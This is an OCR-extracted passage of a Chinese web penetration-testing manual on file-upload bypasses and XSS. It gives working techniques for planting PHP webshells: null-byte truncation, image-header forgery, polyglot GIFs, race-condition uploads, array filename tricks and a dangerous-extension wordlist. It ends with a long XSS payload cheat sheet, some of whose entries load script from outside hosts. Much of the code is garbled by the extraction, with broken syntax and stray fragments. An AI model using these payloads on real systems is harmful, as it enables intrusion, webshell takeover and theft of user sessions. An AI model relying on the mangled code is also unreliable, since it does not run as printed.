代码中使用白名单限制上传的文件后缀名，只允许指定的图片格式。但是$_GET['save_path']服务器接受 客户端的值，这个值可被客户端修改。所以会留下安全问题。 

# 2.5.35. 文件上传参数目录可控攻击

上传参数可控 

当 gpc 关闭的情况下，可以用 $\% 0 0$ 对目录或者文件名进行截断。 

php 版本小于 5.3.4 

首先截断攻击，抓包上传将 $\% 0 0$ 自动截断后门内容。 

例如 $1 . \mathrm { p h p } _ { \cdot 0 } ^ { 0 } 0 0 . 1$ .jpg 变成 1.php 

![](image_渗透测试手册WEB安全漏洞/cacb8b4d31e5ddfaa89d22e734eef78434479fabde818eac710f0d57e623b977.jpg)


# 2.5.36. 目录可控 POST 绕过上传

上面是 GET请求的，可以直接在 url输入 $\% 0 0$ 即可截断，但是在post下直接注入 $\% 0 0$ 是不行的，需要把%00 解码变成空白符，截断才有效。才能把目录截断成文件名。 

# 2.5.37. 目录可控 post 上传代码分析

![](image_渗透测试手册WEB安全漏洞/d70679cd090973b85f565b9122c9ebb5cf60848ca17cca2d0f8995cf875c56ca.jpg)


这段代码同样是白名单限制后缀名，$_POST['save_path']是接收客户端提交的值，客户端可任意修改。所 以会产生安全漏洞。 

# 2.5.38. 目录可控上传攻击

文件名可控，通过抓包修改可控的参数，与不同的中间件的缺陷配合使用。 

使用 $\% 0 0$ 截断文件名 再post环境下 $\% 0 0$ 要经过 decode 但是受 gpc 限制 

使用 burpsutie POST $\% 0 0$ 截断文件名 

![](image_渗透测试手册WEB安全漏洞/48308e03f4f7f05e7cb960135a51c71667ab7da065cf542792cb410e259b8db6.jpg)


![](image_渗透测试手册WEB安全漏洞/8f0db1dc47d6837c9dc027a607cc86122576b6e2f32b1b03c43e8b8a7c212d6e.jpg)


如果目录当前目录不能解析脚本，可以移动到其他目录再进行截断提交。 

![](image_渗透测试手册WEB安全漏洞/1523ac1bc5c3c4e514374485214823941c849dc3381d14c320e399b8131c24d1.jpg)


# 2.5.39. 文件头检测绕过上传

有的文件上传，上传时候会检测头文件，不同的文件，头文件也不尽相同。常见的文件上传图片头检测 它 检测图片是两个字节的长度，如果不是图片的格式，会禁止上传。 

常见的文件头 

JPEG (jpg)，文件头：FFD8FF 

PNG (png)，文件头：89504E47 

GIF (gif)，文件头：47494638 

TIFF (tif)，文件头：49492A00 

Windows Bitmap (bmp)，文件头：424D 

# 2.5.40. 文件头检测上传代码分析

这个是存在文件头检测的上传，getReailFileType 是检测 jpg、png、gif 的文件头 

```txt
$is_upload = false;
$msg = null;
if(aset($Post['submit'])){
$temp_file = $_FILES['upload_file'][$tmp_name'];
$file_type = getRealFileType($temp_file);
if($file_type == 'unknown'){
$msg = "文件未知,上传失败! ";
}else{
$img_path = upload_PATH "/".rand(10, 99).date("YmdHis").".".$.file_type;
if(move上传ed_file($temp_file, $img_path)){$is_upload = true;
} else {
$msg = "上传出错!"
}
} 
```

```matlab
function getReail檔案(\(filename){  
\)file = fopen(\)filename, "rb");  
\(bin = fread(\)file, 2); //只读2字节  
fclose(\(file);  
\)strInfo = @unpack("C2chars", \(bin);  
\(typeCode = intval(\)strInfo['chars1'].\(strInfo['chars2'];  
\)fileName = [];  
switch(\(subtype){  
case 255216:  
\)fileName = 'jpg';  
break;  
case 13780:  
\)fileName = 'png';  
break;  
case 7173:  
\)fileName = 'gif';  
break;  
default:  
\)fileName = 'unknown';  
}  
return \)fileName; 
```

如果上传的文件符合数字即可通过检测。 

# 2.5.41. 文件头检测绕过传攻击方法

1.制作图片一句话，使用 copy 1.gif/b+moon.php shell.php 将 php 文件附加再 jpg 图片上，直接上传即 可。 

![](image_渗透测试手册WEB安全漏洞/1d60bdb5ae53768f8aecae4f4048f0862e4adda4ebafac411ecbda3cf3451cd2.jpg)


本例子因为限制了后缀为 jpg，可以考虑文件包含将图片文件包含进去 getshell 

![](image_渗透测试手册WEB安全漏洞/1ae96791619ddd61ea440d64a283182db74a028fbf0319180601940dcb057b4b.jpg)


![](image_渗透测试手册WEB安全漏洞/a73cc00cf2275c34b2d38946d5cccb2be0ede43892fac9ecb25c3b465293cb16.jpg)


![](image_渗透测试手册WEB安全漏洞/d2fa04a19a689b925f63b6cdb99fdccbcbbb8eed054199ca33ede5b735320a90.jpg)


<table><tr><td>System</td><td>Windows NT MSI 6.2 build 9200</td></tr><tr><td>Build Date</td><td>Jan 6 2011 17:26:08</td></tr><tr><td>Configure Command</td><td>cscript /nologo configure.js --enable-snapshot-build&quot; --enable-debug-pack&quot; --with-snapshot-template=d:\php-sdk\snap_5_2\vc6\x86\template&quot; --with-php-build=d:\php-sdk\snap_5_2\vc6\x86\php_build&quot; --with-pdo-oci=D:\php-sdk\oracle\LSTclient10\sdk\shared&quot; --with-oci8=D:\php-sdk\oracle\Lstantclient10\sdk\shared&quot; --without-pi3web&quot;</td></tr><tr><td>Server API</td><td>Apache 2.0 Handler</td></tr><tr><td>Virtual Directory</td><td>enabled</td></tr></table>

burpsuite 上传的数据包头加上 GIF89a 

# 2.5.42. 图片检测函数绕过上传

查看代码 

```javascript
function isImage(\(filename){  
    \)types = '.jpeg|.png|.gif';  
if(file_exists(\(filename)){  
    \(info = getimagesize(\)filename);  
    \)ext = image_type_to_extension(\(info[2]);  
if(strisos(\(types,\)ext) >= 0) {  
    return \)ext;  
} else {  
    return false;  
}  
} else {  
    return false;  
}  
}  
\(is_upload = false;  
\)msg = null;  
if(isset(\)_POST['submit'])){  
    \)temp_file = \(_.FILES['upload_file']['tmp_name'];  
    \)res = isImage(\(temp_file);  
if(!\$res) {  
    \)msg = "文件未知，上传失败!";  
} else {  
    \)img_path = UPLOAD_PATH/"*.rand(10, 99).date("YmdHis").\(res;  
if(move上传ued_file(\(temp_file,\)img_path)){  
    \)is_upload = true;  
} 
```

getimagesize是获取图片的大小，如果头文件不是图片会报错直接可以用图片马绕过检测。 

![](image_渗透测试手册WEB安全漏洞/e6024c3e0c0419987acfbc155e744ca288a3b20137f38b1a87a63aae1bdfb140.jpg)


![](image_渗透测试手册WEB安全漏洞/e9182ac05ff39dddc2908acc104b44c7e631c9ff4c7fbd49608e225236fab5ac.jpg)


再用文件包含漏洞引入 jpeg图片即可 getshell 

# 2.5.43. 绕过图片二次渲染上传

有些图片上传，会对上传的图片进行二次渲染后在保存，体积可能会更小，图片会模糊一些，但是符合网 站的需求。例如新闻图片封面等可能需要二次渲染，因为原图片占用的体积更大。访问的人数太多时候会 占用，很大带宽。二次渲染后的图片内容会减少，如果里面包含后门代码，可能会被省略。导致上传的图 片马，恶意代码被清除。 

# 2.5.44. 图片二次渲染分析代码

```txt
$is_upload = false;
$msg = null;
if (asset($POST['submit'])){
// 获得上传文件的基本信息,文件名,类型,大小,临时文件路径
$filename = $_FILES['upload_file']['name'];
$filetype = $_FILES['upload_file']['type'];
$tmpname = $_FILES['upload_file']['tmp_name'];
目標_path=Upload_PATH.'/'.basename($_filename));
// 获得上传文件的扩展名
$fileext=substr(strrchr($_filename, ".",1)); 
```

```javascript
}else if((\\(fileext == "gif") && (\\)filetype=="image/gif")){ if.move_uploadled_file(\\)tmpname,\\(target_path)){ //使用上传的图片生成新的图片 \\)im \(=\) imagecreatefromgif(\\(target_path); if(\\)im \(= =\) false){ \\(msg \(=\) "该文件不是gif格式的图片！"; @unlink(\\)target_path); }else{ //给新图片指定文件名 srand(time()); \\)newfilename \(=\) strvalrand())..".gif"; //显示二次渲染后的图片（使用用户上传图片生成的新图片） \\(img_path \)=\( DOWNLOAD_PATH．"/".\\)newfilename; imagegif(\\(im,\\)img_path); @unlink(\\)target_path); \\(is_upload \)=\( true; } } else { \\)msg \(=\) "上传出错！"; } } else{ \\(msg \(=\) "只允许上传后缀为.jpg|.png|.gif的图片文件！"; } } 
```

只允许上传 JPG PNG gif 在源码中使用 imagecreatefromgif 函数对图片进行二次生成。生成的图片保存 在，upload 目录下。 

# 2.5.45. 绕过图片二次渲染攻击。

首先判断图片是否允许上传 gif，gif 图片在二次渲染后，与原图片差别不会太大。所以二次渲染攻击最好 用 git图片马。 

制作图片马 

将原图片上传，下载渲染后的图片进行对比，找相同处，覆盖字符串，填写一句话后门，或者恶意指令。 

![](image_渗透测试手册WEB安全漏洞/37402e271c7006d1f8764536d2945a1215e4b185f18b122d13f5ebf79d627a51.jpg)


原图片与渲染后的图片这个位置的字符串没有改变所在原图片这里替换成<? php phpinfo();?>直接上传即 可。 

![](image_渗透测试手册WEB安全漏洞/9c44448ae12db4f641db6c640fe478a4949c435c48a4f6eba8732df805ba8d23.jpg)


GIF89a,0△（jYSGgG0]U$ss會5（0jQ<;0SfP3T;#AR&N=hCS會:2'gBvC3#Q-*#K&合;F~ KC30OpWEcLUD1u[0gOcM9oowqV@^HWPAc\N000KB1Ap000{ui00GWM=~odUa'c（0？0000 

![](image_渗透测试手册WEB安全漏洞/01e67083c018017d596b0cee59545531ccb12871ec3c1928c21d21e7cacfb807.jpg)


# 2.5.46. 文件上传条件竞争漏洞绕过

在文件上传时，如果逻辑不对，会造成很大危害，例如文件上传时，用 move_uploaded_file 把上传的临 时文件移动到指定目录，接着再用 rename 文件设置为图片格式，如果在 rename 之前 move_uploaded_file 这个步骤 如果这个文件可被客户端访问，这样我们也可以获取一个 webshell。 

# 2.5.47. 文件上传条件竞争源码分析

```txt
$is_upload = false;
$msg = null;
if(isset($Post['submit'])){
$ext Arr = array('jpg', 'png', 'gif');
$file_name = $FILES['upload_file'];
$file_file = $FILES['upload_file'];
$file_ext = substr($file_name, strrpos($file_name, ".")+1);
$upload_file = UPGoad_PATH . '/'. $file_name;
if(move上传owed_file($temp_file, $upload_file)){if(in_array($file_ext, $ext Arr)){$img_path = UPGoad_PATH .'/'. rand(10, 99).date("YmdHis").".$.file_ext;
 renamed($upload_file, $img_path);
$is_upload = true;
}else{
$msg = "只允许上传.jpg|.png|.gif类型文件!";
unlink($upload_file);
}
else{
$msg = '上传出错!";
}
} 
```

采用白名单上传，$upload_file $=$ UPLOAD_PATH . '/' . $file_name; 设置上传路径，后缀名没有限定为 图片类型，接着 move_uploaded_file($temp_file, $upload_file)将图片移动指定的目录，接着使用 rename重名为图片类型。在重名之前如果被浏览器访问，可以得到一个webshell。 

# 2.5.48. 文件上传条件竞争攻击方法

上传 php 后门脚本，上传之后用 burpsutie 设置访问，线程建议体提高一些。 

抓包上传 php文件 设置变量不停的提交这包 

1 2 3   
Target Positions Payloads Options   
② Payload Positions Configure the positions where payloads will be inserted into the base request. The attack type determines the way in which payloads are assigned to payload positions - see help for full details..   
Attack type: Sniper   
POST /Pass-17/index.php?action=show_codoka--$1 HTTP/1.1 Host:localhost User-Agent:Mozilla/5.0 (Windows NT 10.0;Win64; x86pc#89.0;Geeks/20100101 Firefox/89.0 Accept: text/html,application/xhtml+xml,application/xml;q=6.9,image/webp, $\bullet$ q=0.8 Accept language:zh-CH,zh-8.8,zh-TBq=0.7,zh-HBq=0.5,zh-ENq=0.3,enq=0.2 Accept-Encoding:grip, deflate Content-Type multipart/form-data;boundary 3868610153432432292775944690 Content-Length:3TI Origin http://localhost Connection: close Referer:http://localhost/Pass-17/index.php?action=show_code Upgrade-Insecure-Requests:1 3868610153432432292775944690 Content-Biposition: form-data;name="upload_file";filename="l.php" Content-Type:application/ocet-stream $\text{一} \text{中}$ phpphpinfo(0); 3868610153432432292775944690 Content-Biposition: form-data;name="salut" 

需要知道 php的访问路径，抓包 不停的提交访问。 

首先提交访问上传后的 php路径 第二提交上传的文件的数据包即可。 

![](image_渗透测试手册WEB安全漏洞/7e4bb2fa62bbfffa5bcaac07bfb326be1aefdd60f4e66110f6b369f19b56cf43.jpg)


可以看到页面返回 200证明上传成功. 

# 2.5.49. 文件名可控绕过上传

文件上传时,文件名的可被客户端修改控制,会导致漏洞产生。 

# 2.5.50. 文件名控代码分析

![](image_渗透测试手册WEB安全漏洞/591611cf3cb95f8495307f30155f9910e91ac5012a1686a7246a13b432749b6c.jpg)


采用黑名单限制上传文件,但是 $_POST['save_name']文件是可控的,可被客户端任意修改,造成安全漏洞. 

# 2.5.51. 文件名控可控攻击方法

文件名攻击的方法主要有两种 

1.上传文件,文件吗采用 $\% 0 0$ 截断,抓包解码例如 moon.php%00.php 截断后 moon.php 或者使用/. 

2.与 中 间 的 漏 洞 配 合 使 用 例 如 iis6.0 上 传 1.php;1.jpg apache 上 传 1.php.a 也 能 解 析 文 件 a.asp;1.jpg 解析成 asp 

$\% 0 0$ 截断 需要 gpc 关闭 抓包 解码 提交即可 截断文件名 php版本小于 5.3.4 

![](image_渗透测试手册WEB安全漏洞/b66105a40a367a90399c1793c0bc6b11017415f233d0f20b45cea956c9c685be.jpg)


![](image_渗透测试手册WEB安全漏洞/9971bd4b70c3960ac38549ac674c73dfe7b0af0c7c9b0d0aa5349d92b1d2dd53.jpg)


将文件名 1.php;.jpg 改成 iis6.0 可解析文件 

![](image_渗透测试手册WEB安全漏洞/d126a510a9eb91e361adeb12094cf01b454c5558e79949c15602aa9afe31a00a.jpg)


reHaxHTMRender 

<p>请选择要上传的图片：<p> 

-img"> 

g 

1 

ode"> 

p_exists(UPLOf 

AD_PATH)) 

ar 

"php5","php4' 

html.'htm 

'"ascx" 

cer’ 

sr 

fo($f: 

i 

$img path - 

UPLOADPA 

费止保存为该类型文件！ 

共享 

alo 

abt 

# 2.5.53. 数组绕过代码分析

![](image_渗透测试手册WEB安全漏洞/65e6b8fc927afee99ca7f506f913b4269dae11294925117b3afbe5b99206a8e1.jpg)


首先检测文件类型，看到可控参数 save_name 如果不是数组如果后缀名不是图片禁止上传。 

如果是数组绕过图片类型检测 接着处理数组。 

首先 一个例子的处理。 

<?php 

$file= $_GET['save_name']; 

echo $\ S$ file_name $=$ reset($file) . '.' . $file[count($file) - 1]; 

?> 

如果是两个参数 拼接字符串是 xx.php/.png 

![](image_渗透测试手册WEB安全漏洞/396dfc776ad0cf929913b68298e90dba860b675e42a3caeff34df632dff7c773.jpg)


xx.php/.png 

如果下表是 1 为正常图片上传，如果下大于 1 拼接字符串xx.php/. 在 

move_uploaded_file()函数中 /.会自动忽略 所以可以移动到指定目录。 

![](image_渗透测试手册WEB安全漏洞/26f49f6cca736509fddbd0093268e2d487c2640b374cea46d6e1d64071a445da.jpg)


xx.php/. 

# 2.5.54. 数组绕过攻击方法

构造上传表单，设置数组上传。从代码中，可以知道第二个数组必须大于 1 即可 第二个数组的值就获取不 了，字符串拼接起来就是 moon.php/. 就能上传 moon.php 

```html
<!DOCTYPE html>   
<html> <head> <meta charset="UTF-8"> <title></title> </head> <body> <form enctype="multipart/form-data" method="post" action="http://192.168.0.178/Pass-20/index.php"> <p>请选择要上传的图片：<p> <input class="input_file" type="file" name="upload_file"/> <p>保存名称：<p> <input class="input_text" type="text" name="save_name[0]" value="moon.php/" /><br/> <input class="input_text" type="text" name="save_name[3]" value="jpg" /><br/> <input class="button" type="submit" name="submit" value="上传"/> </form> </body> </html> 
```

![](image_渗透测试手册WEB安全漏洞/25cb644a0b0fa0217695cd5723ad48e591208be44a87321d8cebad1867456e5e.jpg)


# 2.5.55. 文件上传其他漏洞

nginx 0.83 /1.jpg%00php 

apahce 1x 或者 $2 \mathrm { x }$ 

当 apache 遇见不认识的后缀名，会从后向前解析例如 1.php.rar 不认识 rar 就向前解析，直到知道它认 识的后缀名。 

phpcgi 漏洞(nginx iis7 或者以上) 上传图片后 1.jpg。访问 1.jpg/1.php 也会解析成 php。 

Apache HTTPD 换行解析漏洞（CVE-2017-15715） 

apache 通过 mod_php 来运行脚本，其 2.4.0-2.4.29 中存在 apache 换行解析漏洞，在解析 php 时 xxx.php\x0A 将被按照 PHP后缀进行解析，导致绕过一些服务器的安全策略。 

# 2.6. 文件上传漏洞通用检测方法

判断是否为黑白名单，如果是白名单 寻找可控参数。如果是黑名单禁止上传，可以用有危害的后缀名批量 提交测试，寻找遗留的执行脚本。 

.php 

.php5 

.php4 

.php3 

.php2 

.html 

.htm 

.phtml 

.pht 

.pHp 

.phP 

.pHp5 

.pHp4 

.pHp3 

.pHp2 

.Html 

.Htm 

.pHtml 

.jsp 

.jspa 

.jspx 

.jsw 

.jsv 

.jspf 

.jtml 

.jSp 

.jSpx 

```txt
. jSpa  
. jSw  
. jSv  
. jSpf  
. jHtml  
. asp  
. aspx  
. asa  
. asax  
. ascx  
. ashx  
. asmx  
. cer  
. aSp  
. aSpx  
. aSa  
. aSax  
. aScx  
. aShx  
. aSmx  
. cEr  
. sWf  
. swf  
. htaccess 
```

使用 burpsuite抓包上传将后缀名设置成变量，把这些文件设置成一个字典批量提交。 

![](image_渗透测试手册WEB安全漏洞/9ae09cb9cab1b9e135bfb32a6d272999145d225758c4eae7336f547c488b9a4b.jpg)


![](image_渗透测试手册WEB安全漏洞/5a4d8970e4b0bcbee9abc358d4ea10daf9884fb6b8876f9dc7b81bb8dd17ac08.jpg)


查看数据包大小 查看确定时候可上传即可。 

# 2.7. 文件上传的防御方法

服务器端使用白名单防御，修复 web中间件的漏洞，禁止客户端存在可控参数，存放文件目录禁止脚本执 行，限制后缀名 一定要设置图片格式 jpg、gif 、png 文件名随机的，不可预测。 

# 2.8. 文件上传的攻击方法

![](image_渗透测试手册WEB安全漏洞/bad4a20e41d4b3b666e991d9d978dd386db11d606313f00251ffab7d47ea4fce.jpg)


# 3. XSS 漏洞

# 3.1. xss 漏洞介绍

XSS攻击全称跨站脚本攻击，是为不和层叠样式表(Cascading Style Sheets, CSS)的缩写混淆，故将跨站 脚本攻击缩写为 XSS，XSS是一种在 web应用中的计算机安全漏洞，它允许恶意web 用户将代码植入到 web 网站里面，供给其它用户访问，当用户访问到有恶意代码的网页就会产生 xss攻击。 

![](image_渗透测试手册WEB安全漏洞/4d2f32179efcc488f2f3ff8be944da8106df8cc7c69a8c8d57a24150512719e5.jpg)


# 3.2. XSS 攻击的危害包括

1、盗取各类用户帐号，如机器登录帐号、用户网银帐号、各类管理员帐号 

2、控制企业数据，包括读取、篡改、添加、删除企业敏感数据的能力 

3、盗窃企业重要的具有商业价值的资料 

4、非法转账 

5、强制发送电子邮件 

6、网站挂马 

7、控制受害者机器向其它网站发起攻击 

# 3.3. xss 防御

XSS防御的总体思路是：对输入(和URL 参数)进行过滤，对输出进行编码。 

也就是对提交的所有内容进行过滤，对 url中的参数进行过滤，过滤掉会导致脚本执行的相关内容；然后 对动态输出到页面的内容进行 html编码，使脚本无法在浏览器中执行。 

# 3.4. xss 漏洞的类型

# 3.4.1. 反射型 XSS

反射型 XSS，非持久化，需要欺骗用户自己去点击链接才能触发 XSS代码。 

反射型xss 攻击的方法，攻击者通过发送邮件或诱导等方法，将包含有 xss恶意链接发送给目标用户，当 目标用户访问该链接时，服务器将接收该用户的请求并进行处理，然后服务器把带有xss 恶意脚本发送给 目标用户的浏览器，浏览器解析这段带有 xss代码的恶意脚本后，就会触发 xss攻击。 

![](image_渗透测试手册WEB安全漏洞/e687bd61175f273a05f327aecebcf19a6848b8d6f2cd537a9dbb47bdd61827dc.jpg)


# 3.4.2. 反射型 xss 代码分析

![](image_渗透测试手册WEB安全漏洞/74a6f1e434494d24d2bd7a42ff7403cb9cb8382ad369703a64d5f82019e1a62b.jpg)


在反射型 xss 代码中，首先判断$_GET['mssage']是否等于 kobe，如果不是则在页面中将$_GET['mssage'] 复制给$html 变量中,而且没有任何过滤再输出到页面中，所以直接输入<script>alert('xss');</script> 页面会直接输出 xss信息，就会造成 xss攻击。 

http://192.168.0.115/06/vul/xss/xss_reflected_get.php?message=%3Cscript%3Ealert(%27xss%27);% 3C/script%3E&submit=submit 

# 3.4.3. 存储型 xss

存储型 XSS，持久化，代码是存储在服务器中的数据库里，如在个人信息或发表文章等地方，可以插入代 码，如果插入的数据没有过滤或过滤不严，那么这些恶意代码没有经过过滤将储存到数据库中，用户访问 

该页面的时候，没有进行编码过滤输出到浏览器上，就会触发代码执行，造成 xss攻击。 

![](image_渗透测试手册WEB安全漏洞/bba6dccb44d435a25e7dd0b4f8f74df4fe4463609c345d1d4fbed68c45f38c80.jpg)


# 3.4.4. 存储型 xss 代码分析

在存储型 xss代码分析中，看到留言的 inster into语句中，直接插入留言信息， 

没有任何过滤，输入恶意代码,这个代码将记录在数据中。 

![](image_渗透测试手册WEB安全漏洞/fad20ee69c7b2267ce665ec6b14af1ccfd127e66939360563fb41edc2f1051fa.jpg)


输入攻击语句 

![](image_渗透测试手册WEB安全漏洞/44285cba1b2978edfad0cec03bc9d5a0c0a7b536e41d8af51df92b6456f63994.jpg)


浏览器在访问该页面的时，恶意代码会从数据库字段里取出这条记录，没有经过任何处理就直接输出。 

![](image_渗透测试手册WEB安全漏洞/eea16619e4c4f6edc5a6d43d6c24d0872cf1f1adc46d47c1d53de27c9850fd6f.jpg)


浏览器访问这个页面，会弹窗显示 xss漏洞。 

![](image_渗透测试手册WEB安全漏洞/1166b5da6ec0fd2094122c0b41d628b4793a71ace01e2f12919fdea3ef620dd2.jpg)


# 3.4.5. dom 型 xss

DOM，全称 Document Object Model，是一个平台和语言都中立的接口，可以使程序和脚本能够动态访问和 更新文档的内容、结构以及样式。 

DOM型 XSS其实是一种特殊类型的反射型 XSS，它是基于 DOM文档对象模型的一种漏洞。 

在网站页面中有许多页面的元素，当页面到达浏览器时浏览器会为页面创建一个顶级的 Document object 文档对象，接着生成各个子文档对象，每个页面元素对应一个文档对象，每个文档对象包含属性、方法和 事件。可以通过 JS脚本对文档对象进行编辑从而修改页面的元素。也就是说，客户端的脚本程序可以通过 DOM来动态修改页面内容，从客户端获取DOM 中的数据并在本地执行。基于这个特性，就可以利用JS脚本 来实现 XSS漏洞的利用。 

以下是一些经常出现 dom xss的关键语句 

document.referer 属性 

window.name 属性 

location 属性 

innerHTML 属性 

documen.write 属性 

![](image_渗透测试手册WEB安全漏洞/85c5d89a3282d49fa341cb00fb888c80925c525de64dfd70b5986306b29404ac.jpg)


# 3.4.6. DOM 型 xss 代码分析

DOM型 xss 程序中，只有 html 代码，dom 通过操作 HTML或者 css 实现 HTML属性、方法、事件，因此程序 中没有与服务器进行交互。 

![](image_渗透测试手册WEB安全漏洞/2c8cc3f525469d21aa4584e59bf3a8c927cb6a3e31dc79653e84249c15379788.jpg)


点击按钮时，会调用 domxss()函数，跟踪domxss函数 

function domxss(){ 

```javascript
var str = document.getElementById("text").value;  
document.getElementById("dom").innerHTML = "<a href='''+str+''>what do you see?</a>";
} 
```

获取 id text 文本的值，修改 id 为 dom 的 html 值，输入 

' onclick="alert('dom xss 漏洞') $^ { \prime \prime } \rangle$ 闭合前面的单引号，即可。 

![](image_渗透测试手册WEB安全漏洞/5f2b0dd02cb7d6a727d6e2cd8578abb8142876c78fefcaf5339643038872d24b.jpg)


# 3.5. xss 测试语句

在网站是否存在 xss漏洞时，应该输入一些标签如<、>输入后查看网页源代码是否过滤标签，如果没过滤， 很大可能存在 xss漏洞。 

常用的测试语句 

$\langle \mathrm{h}5\rangle 1\langle /\mathrm{h}5\rangle$ <span>1</span>  
<script>console.log(1);</script>  
闭合 $3 > <   \text{span}\rangle \text{x} <   / \text{span} > <   "$ $3 > " > <   \text{span}\rangle \text{x} <   / \text{span} > <   ^{\prime}$ 单行注释 $3 > <   \text{span}\rangle \text{x} <   / \text{span} > / /$ 

# 3.6. xss 攻击语句

输入检测确定标签没有过滤后，为了显示存在漏洞，需要插入 xss攻击代码。 

常用的语句 

```html
<script>alert(1)</script>  
<svg onload=alert(1)>  
<a href=javascript:alert(1)>  
<a href='javascript:alert(1)'aa</a>  
(1)普通的XSS JavaScript注入  
<SCRIPT SRC http://3w.org/XSS/xss.js></SCRIPT> 
```

(2)IMG 标签 XSS 使用 JavaScript 命令 <IMG SRC=http://3w.org/XSS/xss.js/> 

(3)IMG标签无分号无引号 <IMG SRC=javascript:alert('XSS')> 

(4)IMG标签大小写不敏感 <IMG SRC=JaVaScRiPt:alert('XSS')> 

(5)HTML 编码(必须有分号) <IMG SRC=javascript:alert("XSS")> 

(6)修正缺陷 IMG 标签 <IMG """><SCRIPT>alert("XSS")</SCRIPT>"> 

(7)formCharCode 标签(计算器) <IMG SRC=javascript:alert(String.fromCharCode(88,83,83))> 

(8)UTF-8 的 Unicode 编码(计算器) <IMG SRC=jav..省略..S')> 

(9)7 位的 UTF-8 的 Unicode 编码是没有分号的(计算器) <IMG SRC=jav..省略..S')> 

(10)十六进制编码也是没有分号(计算器) <IMG SRC=&#x6A&#x61&#x76&#x61..省略..&#x58&#x53&#x53&#x27&#x29> 

(11)嵌入式标签,将 Javascript 分开 <IMG SRC="jav ascript:alert('XSS');"> 

(12)嵌入式编码标签,将 Javascript 分开 

<IMG SRC="jav ascript:alert('XSS');"> 

(13)嵌入式换行符 <IMG SRC="jav ascript:alert('XSS');"> 

(14)嵌入式回车 <IMG SRC="jav ascript:alert('XSS');"> 

(15)嵌入式多行注入 JavaScript,这是 XSS 极端的例子 <IMG $\mathrm { S R C } { = } ^ { \prime \prime }$ javascript:alert('XSS')"> 

(16)解决限制字符(要求同页面) <script>z='document.'</script><script> $\cdot \mathbf { z } { = } _ { \mathrm { Z } } + { \bf \ ' }$ 'write("'</script><script> $\scriptstyle { \mathrm { z = z + } } ^ { \prime }$ '<script'</script><s cript>z=z+' src=ht'</script><script> ${ \bf \chi } _ { ; = } { \bf \chi } _ { 2 } + { \bf \chi } ^ { \star }$ 'tp://ww'</script><script> $\cdot \mathbf { z } { = } _ { \mathrm { Z } } + { \bf \ ' }$ 'w.shell'</script><script> $\cdot \mathbf { z } { = } _ { \mathrm { Z } } + { \bf \ ' }$ .ne t/1.'</script><script>z=z+'js></sc'</script><script>z=z+'ript>")'</script><script>eval_r(z)< 

```vue
<script> 
```

(17)空字符 12-7-1 T00LS - Powered by Discuz! Board 

```txt
https://www.a.com/viewthread.php?action= printable&id=15267 2/6perl -e 'print "<IMG 
```

```batch
SRC=java\0script:alert(\\"XSS\")>";' > out 
```

(18)空字符 2,空字符在国内基本没效果.因为没有地方可以利用 

```perl
perl -e 'print "<SCR\0IPT>alert(\\"XSS\")</SCR\0IPT\";' > out 
```

(19)Spaces 和 meta 前的 IMG 标签 

```javascript
<IMG SRC="javascript:alert('XSS')";> 
```

(20)Non-alpha-non-digit XSS 

```html
<SCRIPT/XSS SRC="http://3w.org/XSS/xss.js"></SCRIPT> 
```

(21)Non-alpha-non-digit XSS to 2 

```txt
<BODY onload!#$%&()*~+-, :, ?@[/\]^`=alert("XSS")> 
```

(22)Non-alpha-non-digit XSS to 3 

```html
<SCRIPT/ SRC="http://3w.org/XSS/xss.js"></script> 
```

(23)双开括号 

```txt
<<SCRIPT>alert("XSS");//<</SCRIPT> 
```

(24)无结束脚本标记(仅火狐等浏览器) 

```erb
<SCRIPT SRHttp://3w.org/XSS/xss.js<B> 
```

(25)无结束脚本标记 2 

<SCRIPT SRC $=$ //3w.org/XSS/xss.js> 

(26)半开的 HTML/JavaScript XSS 

```txt
<IMG SRC="javascript:alert('XSS')" 
```

(27)双开角括号 

<iframe src $\equiv$ http://3w.org/XSS.htm1< 

(28)无单引号 双引号 分号 

<SCRIPT> $\mathrm{a = / XSS / a l e r t(a. s o u r c e) <   / S C R I P T > }$ 

(29)换码过滤的 JavaScript 

```txt
\\";alert('XSS')；// 
```

(30)结束 Title 标签 

```html
</TITLE><SCRIPT>alert("XSS");</SCRIPT> 
```

(31)Input Image 

```txt
<INPUT SRC="javascript:alert('XSS')";> 
```

(32)BODY Image 

```html
<BODYBACKGROUND="javascript:alert('XSS')"> 
```

(33)BODY 标签 

<BODY('XSS')> 

(34)IMG Dynsrc 

<IMG DYNSRC="javascript:alert('XSS')"> 

(35)IMG Lowsrc 

<IMG LOWSRC="javascript:alert('XSS')"> 

(36)BGSOUND 

<BGSOUND SRC="javascript:alert('XSS');"> 

(37)STYLE sheet 

<LINK REL $\varepsilon ^ { \prime \prime }$ stylesheet" HREF $\varprojlim \varprojlim 2$ javascript:alert('XSS');"> 

(38)远程样式表 

<LINK REL="stylesheet" HREF="http://3w.org/xss.css"> 

(39)List-style-image(列表式) 

<STYLE>li {list-style-image: url("javascript:alert('XSS')");}</STYLE><UL><LI>XSS 

(40)IMG VBscript 

<IMG SRC='vbscript:msgbox("XSS")'></STYLE><UL><LI>XSS 

(41)META 链接 url 

<META HTTP-EQUIV="refresh" CONTENT $= ^ { \prime \prime } 0$ ;URL=http://;URL=javascript:alert('XSS');"> 

(42)Iframe 

<IFRAME SRC="javascript:alert('XSS');"></IFRAME> 

(43)Frame 

<FRAMESET><FRAME SRC="javascript:alert('XSS');"></FRAMESET>12-7-1 T00LS - Powered by Discuz! 

Boardhttps://www.a.com/viewthread.php?action=printable&tid=15267 3/6 

(44)Table 

<TABLE BACKGROUND="javascript:alert('XSS')"> 

(45)TD 

<TABLE><TD BACKGROUND="javascript:alert('XSS')"> 

(46)DIV background-image 

<DIV STYLE="background-image: url(javascript:alert('XSS'))"> 

(47)DIV background-image 后加上额外字符(1-32&34&39&160&8192-8&13&12288&65279) 

<DIV STYLE="background-image: url(javascript:alert('XSS'))"> 

(48)DIV expression 

<DIV STYLE $= ^ { \prime \prime }$ width: expression_r(alert('XSS'));"> 

(49)STYLE 属性分拆表达 

<IMG STYLE="xss:expression_r(alert('XSS'))"> 

(50)匿名 STYLE(组成:开角号和一个字母开头) 

<XSS STYLE="xss:expression_r(alert('XSS'))"> 

(51)STYLE background-image 

<STYLE>.XSS{background-image:url("javascript:alert('XSS')");}</STYLE><ACLASS=XSS></A> 

(52)IMG STYLE 方式 

exppression(alert("XSS"))'> 

(53)STYLE background 

<STYLE><STYLEtype $\bullet ^ { \prime \prime }$ text/css">BODY{background:url("javascript:alert('XSS')")}</STYLE> 

(54)BASE 

<BASE HREF="javascript:alert('XSS');//"> 

